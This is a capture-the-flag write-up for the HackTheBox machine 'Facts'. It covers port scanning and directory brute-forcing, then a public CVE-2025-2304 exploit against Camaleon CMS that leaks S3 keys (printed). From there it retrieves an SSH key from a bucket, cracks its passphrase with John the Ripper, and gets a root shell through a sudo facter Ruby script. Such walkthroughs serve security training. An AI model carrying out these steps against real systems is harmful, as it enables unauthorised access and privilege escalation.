# HTB — Facts (Easy/Linux) - Season 10

![HTB](https://img.shields.io/badge/HackTheBox-Facts-9FEF00?style=flat&logo=hackthebox&logoColor=black)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-brightgreen)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Status](https://img.shields.io/badge/Status-Pwned-red)
![Techniques](https://img.shields.io/badge/CVE--2025--2304-Exploitation-orange) ![Techniques](https://img.shields.io/badge/S3-Enumeration-blue)
![PrivEsc](https://img.shields.io/badge/sudo-facter_Misconfiguration-purple)

## Summary

Facts is an Easy Linux machine that requires exploiting a known vulnerability 
(**CVE-2025-2304**) in Camaleon CMS to extract local AWS S3 credentials. 
Enumerating the internal S3 buckets reveals an SSH private key that must be cracked using John the Ripper to gain initial access. 
Privilege escalation is achieved by exploiting a `sudo` misconfiguration on `/usr/bin/facter`, allowing the execution of custom Ruby code to obtain a root shell.

**Attack Chain:** Nmap → Camaleon CMS (CVE-2025-2304) → S3 Bucket Enumeration → SSH Key Cracking → `sudo facter` → Root

---

## Reconnaissance

### Port Scan

Let's start with an Nmap scan to identify the active services on the target machine.
Bash

```bash
nmap -sV -sC -oN nmap_facts 10.129.244.96
```

**Results:**

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.9p1 Ubuntu 3ubuntu3.2 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.26.3 (Ubuntu)
  |_http-title: facts
  |_http-server-header: nginx/1.26.3 (Ubuntu)

![Nmap Scan](screenshots/01-nmap-scan.png)

Nmap reveals two open ports: 22 (SSH) and 80 (HTTP). 
The web server is based on Nginx. Before we can interact with the site properly, we should add the host facts.htb to our /etc/hosts file.

```bash
echo “10.129.244.96 facts.htb” | sudo tee -a /etc/hosts
```

---

## Web Enumeration

When visiting the site on port 80, we are presented with a standard web page. To uncover hidden paths, we launch a directory brute-force attack (e.g., using ffuf or gobuster).

```bash
ffuf -w /usr/share/wordlists/dirb/common.txt -u http://facts.htb/FUZZ
```

The enumeration reveals several interesting directories related to an admin panel (/admin, /admin.php, etc.), all of which redirect with a 302 status to `http://facts.htb/admin/login.`

![Enumeration](screenshots/02-directory-enumeration.png)

By visiting the login page and authenticating (or looking at the panel’s footer), we discover the technology behind the site: **Camaleon CMS**.

A key detail catches our attention in the bottom right corner: the CMS version is **2.9.0.**

![Admin Panel](screenshots/03-admin-panel.png)

---

## Exploitation

### Camaleon CMS (CVE-2025-2304)

Knowing that the server is running **Camaleon CMS 2.9.0**, a quick online search leads us to discover a critical vulnerability known as `CVE-2025-2304`, which allows **privilege escalation** from an authenticated user to an administrator.

We find a public exploit on GitHub (created by `Alien0ne`) and download it to our attacker machine.

![GitHub Exploit](screenshots/04-cve-2025-2304-exploit.png)

We launch the exploit by passing the credentials in our possession **(e.g., mattia:mattia)** to elevate ourselves to admin, extract sensitive information, and then revert to the original role to leave no obvious traces.

```bash
python3 exploit.py -u http://facts.htb -U mattia -P mattia --newpass mattia -e -r
```

The exploit’s output is a goldmine: it manages to extract **local AWS S3 credentials** and **the internal endpoint** used by the server.

- **S3 Access Key**: AKIAA103ACAA5953D888

- **S3 Secret Key**: ELsaDX4pIZYwPJf+dVdUuoHtkwGsRPvKIGCmDfiR

- **S3 Endpoint**: http://localhost:54321 (which becomes http://facts.htb:54321 for us)

![Exploit](screenshots/05-aws-s3-enumeration.png)

---

## S3 Bucket Enumeration

With these keys, we can configure our local AWS CLI to interact with the S3 service exposed by the machine.

```bash
aws configure
# Enter the Access Key and Secret Key we just found
# Default region: us
# Default output format: json
```

Now we can list the available buckets by passing the custom endpoint URL:

```bash
aws --endpoint-url http://facts.htb:54321 s3 ls
```

We find two buckets: `internal` and `randomfacts`. By recursively exploring the `internal` bucket, we discover a `.ssh` folder containing keys!

```Bash
aws --endpoint-url http://facts.htb:54321 s3 ls s3://internal/.ssh/ --recursive
```

Let’s download the `id_ed25519` file (the SSH private key) to our machine.

---

## SSH Key Cracking

We have the private key, but it is protected by a passphrase. To crack it, we’ll use the John the Ripper suite. First, we’ll convert the key into a format that John can read using `ssh2john`:

```Bash
ssh2john id_ed25519 > hash.txt
```

Next, we launch the dictionary attack (using the custom wordlist `my_guess.txt` or the classic `rockyou.txt`):

```Bash
john --wordlist=my_guess.txt hash.txt
```

The password is successfully cracked: `dragonballz`. Now we have everything we need to access the server!

![Exploit](screenshots/05-aws-s3-enumeration.png)

---

## Privilege Escalation

Now that we have everything we need, we can take advantage of the second open port we found earlier: the SSH port (22).

```bash
ssh -i id_ed25519 trivia@facts.htb
```

We’ll use the password we found earlier: `dragonballz`. We’re in!

Now we need to figure out which path we can exploit to gain `root` access, so we’ll use `sudo -l`.

**Path:**

`/usr/bin/facter`

To exploit this path, we’ll use a mini script:

```bash
echo 'Facter.add(:pwn) do
  setcode do
    exec (“/bin/bash -p”)
  end
end' > /tmp/pwn.rb
```

And then we’ll run it: 

```bash
sudo /usr/bin/facter --custom-dir=/tmp pwn
```

![SSH](screenshots/06-ssh-access.png)

We are officially root!!!

Now we just need to find the two flags at hand :)

![FLAG](screenshots/07-root-flag.png.png)

---

## Lessons Learned

### Offensive Perspective
- CMS version disclosure in footer/headers reveals 
  attack surface immediately
- CVE research on specific versions is always the 
  first step after fingerprinting
- Internal services like S3 can expose sensitive 
  data not intended to be public
- SSH private keys in cloud storage are a critical 
  misconfiguration seen in real environments

### Defensive Perspective
- Never expose AWS credentials in application code 
  or accessible storage
- Restrict S3 bucket permissions — internal buckets 
  should never be publicly enumerable
- Audit sudo permissions regularly — facter with 
  NOPASSWD is a direct path to root
- Keep CMS software updated — CVE-2025-2304 had a 
  patch available

---

## Attack Chain Summary

NMAP — 2 ports discovered (22, 80)
↓
Web Enumeration — Admin section find
↓
Camaleon CMS -> CVE-2025-2304
↓
Exploit + AWS settings
↓
John the ripper for the hash
↓
SSH Login 
↓
Sudo -l
↓
Script + Execution
↓
ROOT ✅

---

## References
- [CVE-2025-2304](https://www.cve.org/CVERecord?id=CVE-2025-2304)
- [Camaleon CMS](https://camaleon.tralev.net)
- [GTFOBins — facter](https://gtfobins.github.io/gtfobins/facter/)
- [HackTheBox — Facts](https://app.hackthebox.com/machines/Facts)


